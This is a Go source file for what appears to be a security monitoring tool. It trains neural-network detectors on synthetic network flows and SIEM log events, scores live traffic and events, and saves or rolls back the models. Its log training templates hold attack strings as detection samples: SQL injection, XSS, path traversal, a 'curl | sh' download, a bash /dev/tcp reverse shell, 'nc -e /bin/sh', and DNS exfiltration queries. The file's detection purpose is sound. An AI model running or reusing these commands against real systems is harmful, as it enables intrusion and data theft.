package ml

import (
	"encoding/json"
	"math"
	"math/rand"
	"os"
	"path/filepath"
	"sort"
	"sync"
	"time"

	"github.com/samurai-io/ares/netcap"
	"github.com/samurai-io/ares/siem"
)

var (
	FlowClasses = []string{"normal", "port_scan", "syn_flood", "web_probe", "dns_anomaly"}
	LogClasses  = []string{"benign", "brute_force", "injection", "shell_exec", "dns_exfil"}
)

// ClassMetric reports held-out precision, recall, F1, and support for one class.
type ClassMetric struct {
	Precision float64 `json:"precision"`
	Recall    float64 `json:"recall"`
	F1        float64 `json:"f1"`
	Support   int     `json:"support"`
}

// ModelInfo summarizes one real neural model's architecture, provenance, and validation metrics.
type ModelInfo struct {
	ID            string                 `json:"id"`
	Name          string                 `json:"name"`
	Kind          string                 `json:"kind"` // autoencoder, mlp_classifier
	Task          string                 `json:"task"`
	Architecture  string                 `json:"architecture"`
	Optimizer     string                 `json:"optimizer"`
	Parameters    int                    `json:"parameters"`
	Classes       []string               `json:"classes,omitempty"`
	Features      []string               `json:"features"`
	DatasetSource string                 `json:"dataset_source"`
	TrainSamples  int                    `json:"train_samples"`
	ValSamples    int                    `json:"val_samples"`
	TrainTimeMs   int64                  `json:"train_time_ms"`
	FinalLoss     float64                `json:"final_loss"`
	ValLoss       float64                `json:"val_loss"`
	ValAccuracy   float64                `json:"val_accuracy,omitempty"`
	MacroF1       float64                `json:"macro_f1,omitempty"`
	PerClass      map[string]ClassMetric `json:"per_class,omitempty"`
	Confusion     [][]int                `json:"confusion,omitempty"`
	Threshold     float64                `json:"threshold,omitempty"`
	LossCurve     []float64              `json:"loss_curve"`
	Version       int                    `json:"version"`
	TrainedAt     time.Time              `json:"trained_at"`
}

// LabeledLog allows operators to feed confirmed true/false positives back into Log Threat MLP retraining.
type LabeledLog struct {
	Event siem.Event `json:"event"`
	Label string     `json:"label"` // benign, brute_force, injection, shell_exec, dns_exfil
}

// FlowPrediction combines Autoencoder anomaly scoring + Flow MLP classification for one IP->IP flow.
type FlowPrediction struct {
	SrcIP        string             `json:"src_ip"`
	DstIP        string             `json:"dst_ip"`
	PacketCount  int                `json:"packet_count"`
	ByteCount    int64              `json:"byte_count"`
	Protocols    []string           `json:"protocols"`
	ReconError   float64            `json:"recon_error"`
	Threshold    float64            `json:"threshold"`
	AnomalyScore int                `json:"anomaly_score"` // 0..100
	IsAnomaly    bool               `json:"is_anomaly"`
	Predicted    string             `json:"predicted"`
	Confidence   float64            `json:"confidence"`
	Probs        map[string]float64 `json:"probs"`
}

// LogPrediction reports Log Threat MLP inference on one SIEM event.
type LogPrediction struct {
	EventID    string             `json:"event_id"`
	Message    string             `json:"message"`
	SrcIP      string             `json:"src_ip,omitempty"`
	Predicted  string             `json:"predicted"`
	Confidence float64            `json:"confidence"`
	IsThreat   bool               `json:"is_threat"`
	Probs      map[string]float64 `json:"probs"`
}

type savedBundle struct {
	Autoencoder       *MLP           `json:"autoencoder"`
	FlowScaler        StandardScaler `json:"flow_scaler"`
	AutoencoderThresh float64        `json:"autoencoder_thresh"`
	FlowClassifier    *MLP           `json:"flow_classifier"`
	FlowClsScaler     StandardScaler `json:"flow_cls_scaler"`
	LogClassifier     *MLP           `json:"log_classifier"`
	LogScaler         StandardScaler `json:"log_scaler"`
	Info              []ModelInfo    `json:"info"`
}

// Suite holds all 3 live pure-Go deep learning models with thread-safe inference & hot retraining.
type Suite struct {
	mu                sync.RWMutex
	autoencoder       *MLP
	flowScaler        StandardScaler
	autoencoderThresh float64
	flowClassifier    *MLP
	flowClsScaler     StandardScaler
	logClassifier     *MLP
	logScaler         StandardScaler
	info              []ModelInfo
	dataDir           string
}

// NewSuite loads persisted weights if present, or trains all 3 neural networks cleanly on CPU.
func NewSuite(dataDir string) *Suite {
	s := &Suite{dataDir: dataDir}
	if dataDir != "" {
		if err := s.Load(); err == nil {
			return s
		}
	}
	s.Retrain(nil, 0)
	return s
}

func (s *Suite) Status() []ModelInfo {
	s.mu.RLock()
	defer s.mu.RUnlock()
	out := make([]ModelInfo, len(s.info))
	copy(out, s.info)
	return out
}

func synthFlows(rng *rand.Rand, extraBenign [][]float64) (benignX [][]float64, allX [][]float64, allY []int) {
	gauss := func(mean, std float64) float64 {
		v := mean + rng.NormFloat64()*std
		if v < 0 {
			return 0
		}
		return v
	}
	clamp01 := func(v float64) float64 {
		if v < 0 {
			return 0
		}
		if v > 1 {
			return 1
		}
		return v
	}
	// 0: normal (web browsing, DNS lookup, ARP/ICMP health checks)
	for i := 0; i < 160; i++ {
		x := []float64{
			math.Log1p(gauss(8, 4)),
			gauss(260, 140),
			gauss(120, 70),
			clamp01(gauss(0.65, 0.25)),
			clamp01(gauss(0.15, 0.08)),
			clamp01(gauss(0.55, 0.2)),
			clamp01(gauss(0.1, 0.07)),
			math.Log1p(1 + float64(rng.Intn(2))),
			clamp01(gauss(0.25, 0.2)),
			clamp01(gauss(0.35, 0.22)),
			clamp01(gauss(0.1, 0.1)),
			gauss(3.8, 0.8),
		}
		benignX = append(benignX, x)
		allX = append(allX, x)
		allY = append(allY, 0)
	}
	for _, x := range extraBenign {
		if len(x) == len(FlowFeatureNames) {
			benignX = append(benignX, x)
			allX = append(allX, x)
			allY = append(allY, 0)
		}
	}
	// 1: port_scan (many unique dst ports, high SYN ratio, small packets)
	for i := 0; i < 100; i++ {
		allX = append(allX, []float64{
			math.Log1p(gauss(18, 10)),
			gauss(58, 10),
			gauss(6, 5),
			clamp01(gauss(0.98, 0.02)),
			clamp01(gauss(0.95, 0.05)),
			clamp01(gauss(0.05, 0.04)),
			clamp01(gauss(0.05, 0.05)),
			math.Log1p(gauss(14, 6)),
			0,
			0,
			0,
			gauss(0.3, 0.3),
		})
		allY = append(allY, 1)
	}
	// 2: syn_flood (high packet count, 1-2 dst ports, SYN dominant, tiny len)
	for i := 0; i < 100; i++ {
		allX = append(allX, []float64{
			math.Log1p(gauss(220, 90)),
			gauss(54, 6),
			gauss(4, 3),
			clamp01(gauss(0.99, 0.01)),
			clamp01(gauss(0.97, 0.03)),
			clamp01(gauss(0.02, 0.02)),
			0,
			math.Log1p(1 + float64(rng.Intn(2))),
			0,
			0,
			0,
			0,
		})
		allY = append(allY, 2)
	}
	// 3: web_probe (HTTP/TLS dominant, moderate packets, elevated entropy)
	for i := 0; i < 100; i++ {
		allX = append(allX, []float64{
			math.Log1p(gauss(45, 20)),
			gauss(520, 180),
			gauss(260, 100),
			clamp01(gauss(0.98, 0.02)),
			clamp01(gauss(0.18, 0.08)),
			clamp01(gauss(0.8, 0.12)),
			clamp01(gauss(0.18, 0.1)),
			math.Log1p(1 + float64(rng.Intn(2))),
			0,
			clamp01(gauss(0.88, 0.08)),
			0,
			gauss(5.1, 0.4),
		})
		allY = append(allY, 3)
	}
	// 4: dns_anomaly (UDP/DNS dominant, high entropy or many packets)
	for i := 0; i < 100; i++ {
		allX = append(allX, []float64{
			math.Log1p(gauss(36, 15)),
			gauss(190, 50),
			gauss(45, 20),
			0,
			0,
			0,
			0,
			math.Log1p(1),
			clamp01(gauss(0.96, 0.04)),
			0,
			0,
			gauss(5.4, 0.4),
		})
		allY = append(allY, 4)
	}
	return benignX, allX, allY
}

func synthLogs(rng *rand.Rand) ([][]float64, []int) {
	benignTemplates := []siem.Event{
		{Category: "network", Severity: "info", Outcome: "success", Message: "GET /api/health HTTP/1.1 200 OK"},
		{Category: "auth", Severity: "info", Outcome: "success", Message: "Accepted publickey for deploy from 10.0.0.5 port 52122"},
		{Category: "dns", Severity: "info", Outcome: "success", Message: "Standard query 0x1a2b A api.lab.local"},
		{Category: "web", Severity: "info", Outcome: "success", Message: "GET /static/app.js HTTP/1.1 200 OK"},
		{Category: "ares", Severity: "info", Outcome: "success", Message: "report_export completed for task demo"},
		{Category: "network", Severity: "info", Outcome: "unknown", Message: "ARP Who has 192.0.2.20? Tell 192.0.2.10"},
	}
	bruteTemplates := []siem.Event{
		{Category: "auth", Severity: "medium", Outcome: "failure", Message: "Failed password for invalid user admin from 203.0.113.5 port 44123 ssh2"},
		{Category: "auth", Severity: "high", Outcome: "failure", Message: "Authentication failure for root from 198.51.100.7"},
		{Category: "auth", Severity: "medium", Outcome: "failure", Message: "Failed login attempt for service account api-bot"},
	}
	injTemplates := []siem.Event{
		{Category: "web", Severity: "high", Outcome: "blocked", Message: "GET /search?q=1 UNION SELECT password FROM users HTTP/1.1"},
		{Category: "web", Severity: "high", Outcome: "unknown", Message: "GET /item?id=1' OR 1=1-- HTTP/1.1"},
		{Category: "web", Severity: "medium", Outcome: "unknown", Message: "POST /comment body=<script>alert(1)</script>"},
		{Category: "web", Severity: "high", Outcome: "blocked", Message: "GET /files?path=../../../../etc/passwd HTTP/1.1"},
	}
	shellTemplates := []siem.Event{
		{Category: "process", Severity: "critical", Outcome: "blocked", Message: "exec curl | sh http://example.invalid/stage"},
		{Category: "process", Severity: "high", Outcome: "unknown", Message: "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1"},
		{Category: "process", Severity: "high", Outcome: "blocked", Message: "powershell -enc SQBFAFgA base64 -d payload"},
		{Category: "process", Severity: "high", Outcome: "unknown", Message: "nc -e /bin/sh 192.0.2.99 9001"},
	}
	dnsTemplates := []siem.Event{
		{Category: "dns", Severity: "medium", Outcome: "unknown", Message: "DNS query aGVsbG93b3JsZGRuc3R1bm5lbGluZzAxMjM0NTY3ODkwYWJj.example.invalid TXT"},
		{Category: "dns", Severity: "medium", Outcome: "unknown", Message: "DNS query 4a6b8c9d0e1f2a3b4c5d6e7f8091a2b3c4d5e6f70819.exfil.invalid A"},
	}
	groups := [][]siem.Event{benignTemplates, bruteTemplates, injTemplates, shellTemplates, dnsTemplates}
	var xs [][]float64
	var ys []int
	for label, tpls := range groups {
		count := 100
		if label == 0 {
			count = 160
		}
		for i := 0; i < count; i++ {
			base := tpls[rng.Intn(len(tpls))]
			vec := ExtractLogFeatures(base)
			// Add gentle Gaussian jitter so neural layers generalize beyond exact strings.
			for j := range vec {
				if j <= 4 {
					vec[j] = math.Max(0, vec[j]+rng.NormFloat64()*0.08)
				}
			}
			xs = append(xs, vec)
			ys = append(ys, label)
		}
	}
	return xs, ys
}

func (s *Suite) Retrain(extraBenignFlows [][]float64, seed int64) []ModelInfo {
	return s.RetrainWithFeedback(extraBenignFlows, nil, seed)
}

// RetrainWithFeedback trains all 3 pure-Go neural networks with Adam, records real Precision/Recall/F1
// and confusion matrix metrics, snapshots the previous model for rollback, and saves to disk.
func (s *Suite) RetrainWithFeedback(extraBenignFlows [][]float64, extraLogs []LabeledLog, seed int64) []ModelInfo {
	if seed == 0 {
		seed = time.Now().UnixNano()
	}
	rng := rand.New(rand.NewSource(seed))
	now := time.Now().UTC()
	benignX, flowX, flowY := synthFlows(rng, extraBenignFlows)

	// Snapshot previous weights on disk for safe rollback.
	_ = s.backupPrevious()
	s.mu.RLock()
	nextVersion := 1
	if len(s.info) > 0 && s.info[0].Version > 0 {
		nextVersion = s.info[0].Version + 1
	}
	s.mu.RUnlock()

	// 1. Deep Autoencoder on benign network flows (75/25 split).
	rng.Shuffle(len(benignX), func(i, j int) { benignX[i], benignX[j] = benignX[j], benignX[i] })
	splitAE := len(benignX) * 3 / 4
	var aeScaler StandardScaler
	aeScaler.Fit(benignX[:splitAE])
	aeTrain := make([][]float64, splitAE)
	for i := 0; i < splitAE; i++ {
		aeTrain[i] = aeScaler.Transform(benignX[i])
	}
	aeVal := make([][]float64, len(benignX)-splitAE)
	for i := splitAE; i < len(benignX); i++ {
		aeVal[i-splitAE] = aeScaler.Transform(benignX[i])
	}
	ae := NewMLP([]int{12, 8, 4, 8, 12}, []Activation{ActTanh, ActTanh, ActTanh, ActLinear}, seed+1)
	aeCurve, aeMs := ae.TrainAutoencoder(aeTrain, TrainOpts{Epochs: 65, LR: 0.015, WeightDecay: 1e-4, BatchSize: 16, Seed: seed + 1})
	valErrs := make([]float64, len(aeVal))
	aeValLoss := 0.0
	for i, x := range aeVal {
		e := ReconMSE(x, ae.Forward(x))
		valErrs[i] = e
		aeValLoss += e
	}
	aeValLoss /= math.Max(1, float64(len(aeVal)))
	sort.Float64s(valErrs)
	thresh := aeValLoss * 2.5
	if len(valErrs) > 0 {
		p95 := valErrs[int(float64(len(valErrs)-1)*0.95)]
		if p95*1.5 > thresh {
			thresh = p95 * 1.5
		}
	}
	if thresh < 0.08 {
		thresh = 0.08
	}

	// 2. Deep Flow Attack Classifier MLP (12 -> 24 -> 12 -> 5).
	permF := rng.Perm(len(flowX))
	splitF := len(flowX) * 3 / 4
	fTrainRaw := make([][]float64, splitF)
	fTrainY := make([]int, splitF)
	for i := 0; i < splitF; i++ {
		fTrainRaw[i] = flowX[permF[i]]
		fTrainY[i] = flowY[permF[i]]
	}
	var fScaler StandardScaler
	fScaler.Fit(fTrainRaw)
	fTrain := make([][]float64, splitF)
	for i, x := range fTrainRaw {
		fTrain[i] = fScaler.Transform(x)
	}
	fVal := make([][]float64, len(flowX)-splitF)
	fValY := make([]int, len(flowX)-splitF)
	for i := splitF; i < len(flowX); i++ {
		fVal[i-splitF] = fScaler.Transform(flowX[permF[i]])
		fValY[i-splitF] = flowY[permF[i]]
	}
	fMLP := NewMLP([]int{12, 24, 12, len(FlowClasses)}, []Activation{ActReLU, ActReLU, ActSoftmax}, seed+2)
	fCurve, fMs := fMLP.TrainClassifier(fTrain, fTrainY, TrainOpts{Epochs: 45, LR: 0.012, WeightDecay: 2e-4, BatchSize: 20, Seed: seed + 2})
	fValLoss, fValAcc, fMacroF1, fPerClass, fConf := evalClassifierFull(fMLP, fVal, fValY, FlowClasses)

	// 3. Deep Log Threat Classifier MLP (16 -> 24 -> 12 -> 5).
	logX, logY := synthLogs(rng)
	for _, ll := range extraLogs {
		for ci, name := range LogClasses {
			if ll.Label == name {
				logX = append(logX, ExtractLogFeatures(ll.Event))
				logY = append(logY, ci)
				break
			}
		}
	}
	permL := rng.Perm(len(logX))
	splitL := len(logX) * 3 / 4
	lTrainRaw := make([][]float64, splitL)
	lTrainY := make([]int, splitL)
	for i := 0; i < splitL; i++ {
		lTrainRaw[i] = logX[permL[i]]
		lTrainY[i] = logY[permL[i]]
	}
	var lScaler StandardScaler
	lScaler.Fit(lTrainRaw)
	lTrain := make([][]float64, splitL)
	for i, x := range lTrainRaw {
		lTrain[i] = lScaler.Transform(x)
	}
	lVal := make([][]float64, len(logX)-splitL)
	lValY := make([]int, len(logX)-splitL)
	for i := splitL; i < len(logX); i++ {
		lVal[i-splitL] = lScaler.Transform(logX[permL[i]])
		lValY[i-splitL] = logY[permL[i]]
	}
	lMLP := NewMLP([]int{16, 24, 12, len(LogClasses)}, []Activation{ActReLU, ActReLU, ActSoftmax}, seed+3)
	lCurve, lMs := lMLP.TrainClassifier(lTrain, lTrainY, TrainOpts{Epochs: 45, LR: 0.012, WeightDecay: 2e-4, BatchSize: 20, Seed: seed + 3})
	lValLoss, lValAcc, lMacroF1, lPerClass, lConf := evalClassifierFull(lMLP, lVal, lValY, LogClasses)

	src := "synthetic_baseline"
	if len(extraBenignFlows) > 0 {
		src = "synthetic_baseline + operator_flows"
	}
	logSrc := "synthetic_baseline"
	if len(extraLogs) > 0 {
		logSrc = "synthetic_baseline + soc_feedback"
	}
	info := []ModelInfo{
		{
			ID: "netflow-autoencoder-v1", Name: "Network Flow Autoencoder",
			Kind: "autoencoder", Task: "Unsupervised flow anomaly detection (MSE reconstruction error)",
			Architecture: "12 → 8 (tanh) → 4 (tanh) → 8 (tanh) → 12 (linear)", Optimizer: "Adam (lr=0.015, L2=1e-4)",
			Parameters: ae.ParamCount(), Features: FlowFeatureNames, DatasetSource: src,
			TrainSamples: len(aeTrain), ValSamples: len(aeVal), TrainTimeMs: aeMs,
			FinalLoss: last(aeCurve), ValLoss: aeValLoss, Threshold: thresh, LossCurve: downsample(aeCurve, 20),
			Version: nextVersion, TrainedAt: now,
		},
		{
			ID: "packet-mlp-v1", Name: "Packet Flow Attack Classifier",
			Kind: "mlp_classifier", Task: "Multi-class network flow attack classification",
			Architecture: "12 → 24 (ReLU) → 12 (ReLU) → 5 (Softmax)", Optimizer: "Adam (lr=0.012, L2=2e-4)",
			Parameters: fMLP.ParamCount(), Classes: FlowClasses, Features: FlowFeatureNames, DatasetSource: src,
			TrainSamples: len(fTrain), ValSamples: len(fVal), TrainTimeMs: fMs,
			FinalLoss: last(fCurve), ValLoss: fValLoss, ValAccuracy: fValAcc, MacroF1: fMacroF1,
			PerClass: fPerClass, Confusion: fConf, LossCurve: downsample(fCurve, 20),
			Version: nextVersion, TrainedAt: now,
		},
		{
			ID: "log-mlp-v1", Name: "SIEM Log Threat Classifier",
			Kind: "mlp_classifier", Task: "Multi-class security log threat scoring",
			Architecture: "16 → 24 (ReLU) → 12 (ReLU) → 5 (Softmax)", Optimizer: "Adam (lr=0.012, L2=2e-4)",
			Parameters: lMLP.ParamCount(), Classes: LogClasses, Features: LogFeatureNames, DatasetSource: logSrc,
			TrainSamples: len(lTrain), ValSamples: len(lVal), TrainTimeMs: lMs,
			FinalLoss: last(lCurve), ValLoss: lValLoss, ValAccuracy: lValAcc, MacroF1: lMacroF1,
			PerClass: lPerClass, Confusion: lConf, LossCurve: downsample(lCurve, 20),
			Version: nextVersion, TrainedAt: now,
		},
	}

	s.mu.Lock()
	s.autoencoder = ae
	s.flowScaler = aeScaler
	s.autoencoderThresh = thresh
	s.flowClassifier = fMLP
	s.flowClsScaler = fScaler
	s.logClassifier = lMLP
	s.logScaler = lScaler
	s.info = info
	s.mu.Unlock()
	_ = s.Save()
	return s.Status()
}

func evalClassifierFull(m *MLP, xs [][]float64, ys []int, classes []string) (loss, acc, macroF1 float64, perClass map[string]ClassMetric, conf [][]int) {
	k := len(classes)
	perClass = make(map[string]ClassMetric, k)
	conf = make([][]int, k)
	for i := range conf {
		conf[i] = make([]int, k)
	}
	if len(xs) == 0 {
		return 0, 0, 0, perClass, conf
	}
	correct := 0
	for i, x := range xs {
		probs := m.Forward(x)
		y := ys[i]
		p := probs[y]
		if p < 1e-12 {
			p = 1e-12
		}
		loss -= math.Log(p)
		best := 0
		for c := 1; c < len(probs); c++ {
			if probs[c] > probs[best] {
				best = c
			}
		}
		conf[y][best]++
		if best == y {
			correct++
		}
	}
	f1Sum := 0.0
	f1N := 0
	for c, name := range classes {
		tp := conf[c][c]
		var fp, fn, sup int
		for i := 0; i < k; i++ {
			sup += conf[c][i]
			if i != c {
				fn += conf[c][i]
				fp += conf[i][c]
			}
		}
		prec := 0.0
		if tp+fp > 0 {
			prec = float64(tp) / float64(tp+fp)
		}
		rec := 0.0
		if tp+fn > 0 {
			rec = float64(tp) / float64(tp+fn)
		}
		f1 := 0.0
		if prec+rec > 0 {
			f1 = 2 * prec * rec / (prec + rec)
		}
		perClass[name] = ClassMetric{
			Precision: math.Round(prec*1000) / 1000,
			Recall:    math.Round(rec*1000) / 1000,
			F1:        math.Round(f1*1000) / 1000,
			Support:   sup,
		}
		if sup > 0 {
			f1Sum += f1
			f1N++
		}
	}
	if f1N > 0 {
		macroF1 = math.Round((f1Sum/float64(f1N))*1000) / 1000
	}
	return math.Round((loss/float64(len(xs)))*10000) / 10000, float64(correct) / float64(len(xs)), macroF1, perClass, conf
}

// ScoreFlows runs both Autoencoder and Flow Attack MLP across every flow extracted from pkts.
func (s *Suite) ScoreFlows(pkts []netcap.Packet) []FlowPrediction {
	flows := ExtractFlows(pkts)
	s.mu.RLock()
	defer s.mu.RUnlock()
	out := make([]FlowPrediction, 0, len(flows))
	for _, f := range flows {
		xAE := s.flowScaler.Transform(f.Features)
		recon := ReconMSE(xAE, s.autoencoder.Forward(xAE))
		ratio := recon / math.Max(s.autoencoderThresh, 1e-6)
		score := int(math.Round(math.Min(100, ratio*50)))

		xCls := s.flowClsScaler.Transform(f.Features)
		probs := s.flowClassifier.Forward(xCls)
		best := 0
		pMap := map[string]float64{}
		for i, c := range FlowClasses {
			pMap[c] = math.Round(probs[i]*1000) / 1000
			if probs[i] > probs[best] {
				best = i
			}
		}
		out = append(out, FlowPrediction{
			SrcIP: f.SrcIP, DstIP: f.DstIP, PacketCount: f.PacketCount, ByteCount: f.ByteCount,
			Protocols: f.Protocols, ReconError: math.Round(recon*10000) / 10000,
			Threshold: math.Round(s.autoencoderThresh*10000) / 10000, AnomalyScore: score,
			IsAnomaly: recon > s.autoencoderThresh, Predicted: FlowClasses[best],
			Confidence: math.Round(probs[best]*1000) / 1000, Probs: pMap,
		})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].AnomalyScore > out[j].AnomalyScore })
	return out
}

// ScoreEvents runs the Log Threat MLP across normalized SIEM events.
func (s *Suite) ScoreEvents(events []siem.Event) []LogPrediction {
	s.mu.RLock()
	defer s.mu.RUnlock()
	out := make([]LogPrediction, 0, len(events))
	for _, ev := range events {
		x := s.logScaler.Transform(ExtractLogFeatures(ev))
		probs := s.logClassifier.Forward(x)
		best := 0
		pMap := map[string]float64{}
		for i, c := range LogClasses {
			pMap[c] = math.Round(probs[i]*1000) / 1000
			if probs[i] > probs[best] {
				best = i
			}
		}
		out = append(out, LogPrediction{
			EventID: ev.ID, Message: ev.Message, SrcIP: ev.SrcIP,
			Predicted: LogClasses[best], Confidence: math.Round(probs[best]*1000) / 1000,
			IsThreat: best != 0 && probs[best] >= 0.5, Probs: pMap,
		})
	}
	return out
}

func (s *Suite) weightsPath() string {
	return filepath.Join(s.dataDir, "ares_ml_models.json")
}

func (s *Suite) prevWeightsPath() string {
	return filepath.Join(s.dataDir, "ares_ml_models.prev.json")
}

func (s *Suite) backupPrevious() error {
	if s.dataDir == "" {
		return nil
	}
	b, err := os.ReadFile(s.weightsPath())
	if err != nil {
		return err
	}
	return os.WriteFile(s.prevWeightsPath(), b, 0o600)
}

// Rollback restores the previous persisted neural-network snapshot.
func (s *Suite) Rollback() ([]ModelInfo, error) {
	if s.dataDir == "" {
		return nil, os.ErrNotExist
	}
	b, err := os.ReadFile(s.prevWeightsPath())
	if err != nil {
		return nil, err
	}
	var bundle savedBundle
	if err := json.Unmarshal(b, &bundle); err != nil {
		return nil, err
	}
	if bundle.Autoencoder == nil || bundle.FlowClassifier == nil || bundle.LogClassifier == nil {
		return nil, os.ErrInvalid
	}
	s.mu.Lock()
	s.autoencoder = bundle.Autoencoder
	s.flowScaler = bundle.FlowScaler
	s.autoencoderThresh = bundle.AutoencoderThresh
	s.flowClassifier = bundle.FlowClassifier
	s.flowClsScaler = bundle.FlowClsScaler
	s.logClassifier = bundle.LogClassifier
	s.logScaler = bundle.LogScaler
	s.info = bundle.Info
	s.mu.Unlock()
	_ = os.WriteFile(s.weightsPath(), b, 0o600)
	return s.Status(), nil
}

func (s *Suite) Save() error {
	if s.dataDir == "" {
		return nil
	}
	s.mu.RLock()
	bundle := savedBundle{
		Autoencoder: s.autoencoder, FlowScaler: s.flowScaler, AutoencoderThresh: s.autoencoderThresh,
		FlowClassifier: s.flowClassifier, FlowClsScaler: s.flowClsScaler,
		LogClassifier: s.logClassifier, LogScaler: s.logScaler, Info: s.info,
	}
	s.mu.RUnlock()
	if err := os.MkdirAll(s.dataDir, 0o700); err != nil {
		return err
	}
	b, err := json.Marshal(bundle)
	if err != nil {
		return err
	}
	return os.WriteFile(s.weightsPath(), b, 0o600)
}

func (s *Suite) Load() error {
	b, err := os.ReadFile(s.weightsPath())
	if err != nil {
		return err
	}
	var bundle savedBundle
	if err := json.Unmarshal(b, &bundle); err != nil {
		return err
	}
	if bundle.Autoencoder == nil || bundle.FlowClassifier == nil || bundle.LogClassifier == nil {
		return os.ErrInvalid
	}
	s.mu.Lock()
	s.autoencoder = bundle.Autoencoder
	s.flowScaler = bundle.FlowScaler
	s.autoencoderThresh = bundle.AutoencoderThresh
	s.flowClassifier = bundle.FlowClassifier
	s.flowClsScaler = bundle.FlowClsScaler
	s.logClassifier = bundle.LogClassifier
	s.logScaler = bundle.LogScaler
	s.info = bundle.Info
	s.mu.Unlock()
	return nil
}

func last(xs []float64) float64 {
	if len(xs) == 0 {
		return 0
	}
	return math.Round(xs[len(xs)-1]*10000) / 10000
}

func downsample(xs []float64, n int) []float64 {
	if len(xs) <= n {
		out := make([]float64, len(xs))
		for i, v := range xs {
			out[i] = math.Round(v*10000) / 10000
		}
		return out
	}
	out := make([]float64, 0, n)
	for i := 0; i < n; i++ {
		idx := i * (len(xs) - 1) / (n - 1)
		out = append(out, math.Round(xs[idx]*10000)/10000)
	}
	return out
}
